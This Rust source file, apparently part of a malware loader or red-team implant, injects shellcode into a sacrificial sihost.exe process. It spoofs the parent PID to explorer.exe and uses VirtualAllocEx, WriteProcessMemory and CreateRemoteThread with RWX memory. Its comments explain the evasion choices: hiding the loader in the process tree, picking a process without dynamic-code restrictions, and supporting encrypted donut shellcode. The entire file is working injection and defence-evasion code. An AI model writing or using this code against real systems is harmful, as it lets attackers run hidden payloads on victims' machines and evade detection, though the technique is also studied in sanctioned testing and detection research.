// injection.rs
// Spawns a sacrificial process with a spoofed parent PID, then injects
// shellcode into it via VirtualAllocEx -> WriteProcessMemory -> CreateRemoteThread.

use std::ffi::c_void;

use windows::Win32::Foundation::{CloseHandle, HANDLE};
use windows::Win32::System::Diagnostics::Debug::WriteProcessMemory;
use windows::Win32::System::Memory::{
    VirtualAllocEx, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READWRITE,
};
use windows::Win32::System::Threading::{
    CreateProcessW, CreateRemoteThread, DeleteProcThreadAttributeList,
    InitializeProcThreadAttributeList, OpenProcess, UpdateProcThreadAttribute,
    CREATE_SUSPENDED, EXTENDED_STARTUPINFO_PRESENT, LPPROC_THREAD_ATTRIBUTE_LIST,
    PROCESS_ALL_ACCESS, PROCESS_INFORMATION, STARTUPINFOEXW, STARTUPINFOW,
};

use crate::utils::to_wide_null;

// PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = ProcThreadAttributeValue(0, FALSE, TRUE, FALSE)
// = (0 & 0xFFFF) | 0x00020000 = 0x00020000
const PARENT_PROCESS_ATTR: usize = 0x00020000;

/// Inject `shellcode` into a freshly spawned sacrificial process.
/// The new process will appear in the process tree as a child of `parent_pid`
/// (explorer.exe), not of our loader.
pub fn inject(parent_pid: u32, shellcode: &[u8]) -> Result<(), String> {
    unsafe {
        // ── Step 1: Open a handle to the spoofed parent ──────────────────────
        let parent_handle = OpenProcess(PROCESS_ALL_ACCESS, false, parent_pid)
            .map_err(|e| format!("OpenProcess failed: {e}"))?;

        // ── Step 2: Build a PROC_THREAD_ATTRIBUTE_LIST ────────────────────────
        // First call with null list just returns the required buffer size.
        let mut attr_size: usize = 0;
        let _ = InitializeProcThreadAttributeList(
            LPPROC_THREAD_ATTRIBUTE_LIST(std::ptr::null_mut()),
            1, 0, &mut attr_size,
        );

        let mut attr_buf = vec![0u8; attr_size];
        let attr_list = LPPROC_THREAD_ATTRIBUTE_LIST(attr_buf.as_mut_ptr() as *mut _);

        // Second call actually initialises the list in our buffer.
        InitializeProcThreadAttributeList(attr_list, 1, 0, &mut attr_size)
            .map_err(|e| format!("InitializeProcThreadAttributeList failed: {e}"))?;

        // Tell Windows: inherit this handle as the new process's parent.
        UpdateProcThreadAttribute(
            attr_list,
            0,
            PARENT_PROCESS_ATTR,
            Some(&parent_handle as *const HANDLE as *const c_void),
            std::mem::size_of::<HANDLE>(),
            None,
            None,
        )
        .map_err(|e| format!("UpdateProcThreadAttribute failed: {e}"))?;

        // ── Step 3: Populate STARTUPINFOEXW ──────────────────────────────────
        // cb must be sizeof(STARTUPINFOEXW) — this tells CreateProcessW
        // that we are passing the extended struct, not just STARTUPINFOW.
        let mut si_ex: STARTUPINFOEXW = std::mem::zeroed();
        si_ex.StartupInfo.cb = std::mem::size_of::<STARTUPINFOEXW>() as u32;
        si_ex.lpAttributeList = attr_list;

        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        // ── Step 4: Spawn sacrificial process (suspended, spoofed parent) ────
        // sihost.exe — Shell Infrastructure Host. Runs per user session,
        // not a COM surrogate, no ACG/dynamic code policy restrictions.
        let mut target_path = to_wide_null("C:\\Windows\\System32\\sihost.exe");

        CreateProcessW(
            None,
            windows::core::PWSTR(target_path.as_mut_ptr()),
            None,
            None,
            false,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_SUSPENDED,
            None,
            None,
            // Cast &STARTUPINFOEXW -> *const STARTUPINFOW.
            // Safe: STARTUPINFOEXW starts with STARTUPINFOW, cb signals extended.
            &si_ex as *const STARTUPINFOEXW as *const STARTUPINFOW,
            &mut pi,
        )
        .map_err(|e| format!("CreateProcessW failed: {e}"))?;

        // ── Step 5: Allocate RWX memory in the remote process ─────────────────
        // donut shellcode with -e 3 (encrypted) self-modifies at startup to
        // decrypt itself — it requires write access during execution. RW→RX
        // promotion breaks this. RWX is unavoidable until a non-self-modifying
        // shellcode format replaces donut.
        let remote_mem = VirtualAllocEx(
            pi.hProcess,
            None,
            shellcode.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );

        if remote_mem.is_null() {
            return Err("VirtualAllocEx failed".into());
        }

        // ── Step 6: Write shellcode into the remote process ───────────────────
        WriteProcessMemory(
            pi.hProcess,
            remote_mem,
            shellcode.as_ptr() as *const c_void,
            shellcode.len(),
            None,
        )
        .map_err(|e| format!("WriteProcessMemory failed: {e}"))?;

        // ── Step 7: Kick off execution ────────────────────────────────────────
        // Transmute the remote memory address into a thread start function pointer.
        let thread_start: unsafe extern "system" fn(*mut c_void) -> u32 =
            std::mem::transmute(remote_mem);

        CreateRemoteThread(
            pi.hProcess,
            None,
            0,
            Some(thread_start),
            None,
            0,
            None,
        )
        .map_err(|e| format!("CreateRemoteThread failed: {e}"))?;

        // ── Step 8: Clean up handles ──────────────────────────────────────────
        DeleteProcThreadAttributeList(attr_list);
        // attr_buf (the backing allocation) drops here automatically
        let _ = CloseHandle(parent_handle);
        let _ = CloseHandle(pi.hProcess);
        let _ = CloseHandle(pi.hThread);

        Ok(())
    }
}
